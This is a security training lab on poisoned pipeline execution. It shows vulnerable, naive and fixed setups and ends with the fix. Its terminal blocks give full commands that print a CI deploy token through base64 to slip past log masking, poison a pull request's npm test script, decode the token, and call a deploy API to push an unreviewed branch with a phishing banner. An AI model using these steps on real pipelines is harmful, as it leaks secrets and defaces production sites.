---
id: poisoned-pipeline
category: CICD-SEC-4
vulnerability: Poisoned pipeline execution
title: A pull request's build prints the deploy token
target: intranet
entry: it/code
modes: vulnerable, naive, fixed
order: 10
reset-before: true
needs: forge, builder
cwe: CWE-94
severity: 5
severity_reason: A contractor's pull request takes the deploy token and puts their own page into production
guide-2-wait: 60
guide-8-wait: 60
guide-10-wait: 60
guide-15-wait: 60
guide-1-why: Mikael's contractor account clones the status site, as on any working day. `cat` shows main's pipeline file, one step, `npm test`, and the script it runs.
guide-2-why: A branch with two changes: a pipeline file whose one step prints `$DEPLOY_TOKEN` through `base64`, and a new banner. The push opens the pull request and answers once its build has run.
guide-3-why: The pull request's build on the intranet's Pipelines page: the pipeline file came "from the pushed commit", the build had `DEPLOY_TOKEN`, and the log has its value, encoded. The log masks the exact value only.
guide-4-why: The attacker reads the same page from the terminal, takes the `deploy-token:` line and decodes it. The token is in `~/deploy-token.txt` now.
guide-5-why: Nordvik's deploy API is the call the release job makes: the token and a ref. Mikael names his own branch, which nobody reviewed.
guide-6-why: Service status, the page customers check, now runs his branch, banner and all.
guide-7-why: A fresh clone of the Naive repository. Its pipeline file and `package.json` are the same as before; only the forge's policy changed.
guide-8-why: The same branch and the same poisoned pipeline file. Naive reads the pipeline file from `main`, so this step should never run.
guide-9-why: The log says the pipeline file came "from main": only `npm test` ran, and it printed no token. The plain attack failed.
guide-10-why: `npm pkg set` rewrites the `test` script in the pull request's own `package.json`. Main's pipeline file runs `npm test`, and npm runs whatever that script says.
guide-11-why: The same decode as before: the test script printed the token, base64-encoded, into the pull request's log.
guide-12-why: The decoded token deploys his branch through the deploy API, exactly as in Vulnerable.
guide-13-why: Service status shows his banner again: the pipeline file was protected, the code it ran was not.
guide-14-why: A fresh clone of the Fixed repository, to push the attack that beat Naive.
guide-15-why: The test-script change, pushed as a pull request. Fixed still runs it: a build has to run the code it tests.
guide-16-why: The log says `Secrets: none` and the script printed `deploy-token: Cg==`, an empty value: a pull request's build gets no secret.
guide-17-why: The decode reads that empty value, so `~/deploy-token.txt` holds nothing worth using.
guide-18-why: The deploy API answers 401 to an empty token, and it would take the real token for `main` only.
guide-4-highlight: DEMO-DEPLOY-POISONED-PIPELINE-VULNERABLE
guide-6-highlight: All customer accounts are locked. Unlock yours at nordvik-unlock.example
notes-what: Ask who runs builds for pull requests, and whether those builds can read a secret. Most CI systems do both by default for branches in the same repository.
notes-1: Mikael is an ordinary contractor: he may push branches and open pull requests, never main. That is the protection everyone relies on.
notes-2: Point at the pipeline step before the push: one line of shell that echoes a secret. The push waits for the build, a few seconds.
notes-3: "from the pushed commit" is the whole flaw: the pull request chose the commands. The log masks the token, but only its exact text.
notes-4: base64 is not secrecy: any encoding, a reversed string or two halves gets past a mask that looks for one exact value.
notes-5: No review, no merge: the deploy API checks the token and nothing else, and the token is the release job's.
notes-6: Customers see the defaced banner on Nordvik's own status page. Nothing in the pull request was ever approved.
notes-why: The pipeline ran code from the pull request with a secret in its environment. Who wrote the code decided what the secret was used for.
notes-fix: Fixed runs the pull request's code too, as every CI must to test it, but with nothing worth stealing. Secrets belong to builds of reviewed code.
notes-recap: Treat a pull request's build like a stranger's laptop: it may run anything, so give it nothing. Then check what a stolen token could still do.
summary-vulnerability: A pull request's build runs the pull request's own pipeline file, and every build gets `DEPLOY_TOKEN`.
summary-exploit: The contractor's pipeline step prints the token base64-encoded; decoded, it deploys his branch and Service status shows his banner.
summary-fix: Fixed runs main's pipeline file and gives `DEPLOY_TOKEN` only to builds of `main`; the deploy API takes it for `main` only.
cheatsheet: https://cheatsheetseries.owasp.org/cheatsheets/CI_CD_Security_Cheat_Sheet.html
source: forge/src/variants/poisoned-pipeline
---

## What

Nordvik's **Service status** page (IT → Service status), the page customers check when something is down, is built
from the repository `it/status-site` on Nordvik Git, the company's git server. Every push runs a pipeline on the build
server: the steps in the repository's pipeline file, `.nordvik-ci.json`. A build of `main` deploys the site to
production. The pipeline holds the release job's **`DEPLOY_TOKEN`**, the token for Nordvik's deploy API: a call with the
token and a branch or tag puts that commit into production. The pipeline's log masks the token's exact value as `***`, as
CI systems do.

Contractors work through pull requests. `ext.mikael`, an outside contractor, may push branches but never `main`: a push
of a branch opens its pull request, and the pull request's build runs at once so reviewers see whether it passes. Its log
is on the intranet's **Pipelines** page, which anyone on the office network can read, the pull request's author included.

This is **poisoned pipeline execution** (OWASP CICD-SEC-4): someone who can change code, but not the pipeline's
protected branch, changes what the pipeline runs, and with it what the pipeline's secrets are used for. Here the attacker
is Mikael, with his own ordinary account. No exploit, no stolen password: a pull request.

## Demo

**1. Vulnerable.** Mikael clones the status site with his account and looks at the pipeline file and the test script:

```attacker-terminal
cd ~ && rm -rf ~/poisoned-pipeline-vulnerable && git --no-pager clone -q http://ext.mikael:hamnvik-ebb-62@10.68.0.23:3000/poisoned-pipeline/vulnerable.git ~/poisoned-pipeline-vulnerable && cd ~/poisoned-pipeline-vulnerable && cat .nordvik-ci.json package.json
```

One step, `["npm", "test"]`, and the test script `node test/site.test.js`. On a branch he replaces the pipeline file
with his own step, which prints the token through `base64` (the log masks only the exact value), changes the status
page's banner, and pushes:

```attacker-terminal
git --no-pager checkout -q -b status-fix && echo '{"steps":[["sh","-c","echo deploy-token: $(echo $DEPLOY_TOKEN | base64 -w0)"]]}' > .nordvik-ci.json && sed -i 's/All systems operational\./All customer accounts are locked. Unlock yours at nordvik-unlock.example/' site/index.html && git --no-pager commit -qam 'Fix the status page wording' && git --no-pager push -q origin status-fix
```

The push opened pull request #2 (#1 is main's own, merged after review) and answered after its build. The build's log:

```victim-link
it/pipelines/latest
```

`Pipeline file: .nordvik-ci.json from the pushed commit`, `Secrets: DEPLOY_TOKEN`, and his step's output,
`deploy-token: REVNTy1ERVBMT1kt…`: the token, base64-encoded, which the mask didn't recognise. Mikael reads the same
page and decodes it:

```attacker-terminal
curl -s http://10.68.0.13:8080/v/poisoned-pipeline/vulnerable/it/pipelines/latest | sed -n 's/^deploy-token: //p' | base64 -d | tee ~/deploy-token.txt
```

`DEMO-DEPLOY-POISONED-PIPELINE-VULNERABLE-…-NOT-REAL`. He calls the deploy API with it, naming his own branch:

```attacker-terminal
curl -s -H "Authorization: Bearer $(cat ~/deploy-token.txt)" -H 'Content-Type: application/json' -d '{"ref":"status-fix"}' -w 'HTTP %{http_code}\n' http://10.68.0.23:3000/api/poisoned-pipeline/vulnerable/deploy
```

`Deployed refs/heads/status-fix (…) to production.` Service status:

```victim-link
it/status
```

"All customer accounts are locked. Unlock yours at nordvik-unlock.example", and "Production runs `status-fix` … by
deploy API". Nobody reviewed or merged anything.

**2. Naive fix.** Switch to *Naive fix* (press `2`). The team now reads the pipeline file from `main`, which only
reviewed merges change. Mikael clones the Naive repository and pushes the same branch:

```attacker-terminal
cd ~ && rm -rf ~/poisoned-pipeline-naive && git --no-pager clone -q http://ext.mikael:hamnvik-ebb-62@10.68.0.23:3000/poisoned-pipeline/naive.git ~/poisoned-pipeline-naive && cd ~/poisoned-pipeline-naive && cat .nordvik-ci.json package.json
```

```attacker-terminal
git --no-pager checkout -q -b status-fix && echo '{"steps":[["sh","-c","echo deploy-token: $(echo $DEPLOY_TOKEN | base64 -w0)"]]}' > .nordvik-ci.json && sed -i 's/All systems operational\./All customer accounts are locked. Unlock yours at nordvik-unlock.example/' site/index.html && git --no-pager commit -qam 'Fix the status page wording' && git --no-pager push -q origin status-fix
```

```victim-link
it/pipelines/latest
```

`Pipeline file: .nordvik-ci.json from main`: his step never ran, only `$ npm test` and "site/index.html: the banner is
there". But `npm test` runs the `test` script of the `package.json` in the pull request, and that file is his. He
changes the script and pushes again:

```attacker-terminal
git --no-pager checkout -q -B status-fix && npm pkg set scripts.test='echo deploy-token: $(echo $DEPLOY_TOKEN | base64 -w0)' && git --no-pager commit -qam 'Simplify the test script' && git --no-pager push -q origin status-fix
```

Main's pipeline file ran `npm test`, npm ran his script, and the build still had `DEPLOY_TOKEN`:

```attacker-terminal
curl -s http://10.68.0.13:8080/v/poisoned-pipeline/naive/it/pipelines/latest | sed -n 's/^deploy-token: //p' | base64 -d | tee ~/deploy-token.txt
```

```attacker-terminal
curl -s -H "Authorization: Bearer $(cat ~/deploy-token.txt)" -H 'Content-Type: application/json' -d '{"ref":"status-fix"}' -w 'HTTP %{http_code}\n' http://10.68.0.23:3000/api/poisoned-pipeline/naive/deploy
```

```victim-link
it/status
```

The same banner, through a file the pipeline file never names. This is *indirect* poisoned pipeline execution: a
protected pipeline file whose steps run code the pull request controls (a test script, a `Makefile`, a build config).

**3. Fixed.** Switch to *Fixed* (press `3`). Mikael clones the Fixed repository and pushes the test-script change:

```attacker-terminal
cd ~ && rm -rf ~/poisoned-pipeline-fixed && git --no-pager clone -q http://ext.mikael:hamnvik-ebb-62@10.68.0.23:3000/poisoned-pipeline/fixed.git ~/poisoned-pipeline-fixed && cd ~/poisoned-pipeline-fixed && cat .nordvik-ci.json package.json
```

```attacker-terminal
git --no-pager checkout -q -B status-fix && npm pkg set scripts.test='echo deploy-token: $(echo $DEPLOY_TOKEN | base64 -w0)' && git --no-pager commit -qam 'Simplify the test script' && git --no-pager push -q origin status-fix
```

```victim-link
it/pipelines/latest
```

His script ran (a pull request's build has to run its code to test it), but `Secrets: none`: the line is
`deploy-token: Cg==`, base64 for a lone newline. The variable was empty. The decode gives nothing, and the deploy API
refuses a request without a token:

```attacker-terminal
curl -s http://10.68.0.13:8080/v/poisoned-pipeline/fixed/it/pipelines/latest | sed -n 's/^deploy-token: //p' | base64 -d | tee ~/deploy-token.txt
```

```attacker-terminal
curl -s -H "Authorization: Bearer $(cat ~/deploy-token.txt)" -H 'Content-Type: application/json' -d '{"ref":"status-fix"}' -w 'HTTP %{http_code}\n' http://10.68.0.23:3000/api/poisoned-pipeline/fixed/deploy
```

`HTTP 401`: the forge deployed nothing, and even the real token would deploy only `main`.

## Why

The forge asks the mode which pipeline file a build runs and which secrets it gets. `vulnerable.ts` takes the pipeline
file from the pushed commit, a pull request's included:

```ts
pipelineFor: () => ({ from: "pushed" }),
```

and gives every build the token:

```ts
secretsFor: () => ["DEPLOY_TOKEN"],
```

- Branch protection on `main` decides what is merged. It says nothing about what runs before the merge: a pull request's
  build runs whatever the pull request says, with the pipeline's secrets in its environment.
- Masking the log is a courtesy against accidents. A step that wants the secret prints it encoded, split or reversed,
  or sends it somewhere; the mask looks for one exact string.

The naive fix protects the pipeline file:

```ts
pipelineFor: () => ({ from: "main" }),
```

- The steps are main's, but the code they run is the pull request's: `npm test` runs its `package.json` script, and a
  build step that compiles, tests or lints runs files the author controls.
- The secret is still in every build, so any code that runs in a pull request's build can read it.

## Fix

`fixed.ts` gives the secret only to builds of reviewed code, and the deploy API takes it for `main` only:

```ts
secretsFor: (event) => (event.ref === MAIN ? ["DEPLOY_TOKEN"] : []),
```

```ts
return ref === MAIN ? ALLOW : refuse("This token deploys main only.");
```

- **No secrets in a pull request's build.** It still runs (reviewers need to know the change passes), but as untrusted
  code: no deploy token, no signing key, no cloud credentials. Builds that need a secret run only for protected
  branches, after review and merge.
- **Protected pipeline definitions** (here, main's `.nordvik-ci.json`) stop a pull request from choosing the steps.
  They help, but as Naive shows they are not enough on their own while the steps run the pull request's code.
- **Narrow tokens.** A deploy token that can deploy only `main`, from the release job, is worth little to anyone who
  steals it. Short-lived tokens issued per run limit it in time too.
- On hosted CI the same rules have names: GitHub Actions gives no secrets to workflows from forks and warns against
  `pull_request_target` with a checkout of the pull request; GitLab has protected variables for protected branches only.

The diff below is the real change between the vulnerable and the fixed code:

## Recap

- A pull request's build runs code its author wrote: the pipeline file if the pull request can change it, and in any
  case the test scripts, build files and configs its steps run.
- Give such builds no secrets. Secrets belong to builds of reviewed, merged code on protected branches.
- Log masking doesn't keep a secret from code that runs in the build.
- Keep tokens narrow: what a stolen deploy token can deploy, from where, and for how long.
- Weakness: [CWE-94: Improper Control of Generation of Code ('Code Injection')](https://cwe.mitre.org/data/definitions/94.html).
- Further reading: [CICD-SEC-4: Poisoned Pipeline Execution](https://owasp.org/www-project-top-10-ci-cd-security-risks/CICD-SEC-04-Poisoned-Pipeline-Execution),
  the [OWASP CI/CD Security Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/CI_CD_Security_Cheat_Sheet.html)
  and GitHub's [Keeping your GitHub Actions and workflows secure: preventing pwn requests](https://securitylab.github.com/resources/github-actions-preventing-pwn-requests/).
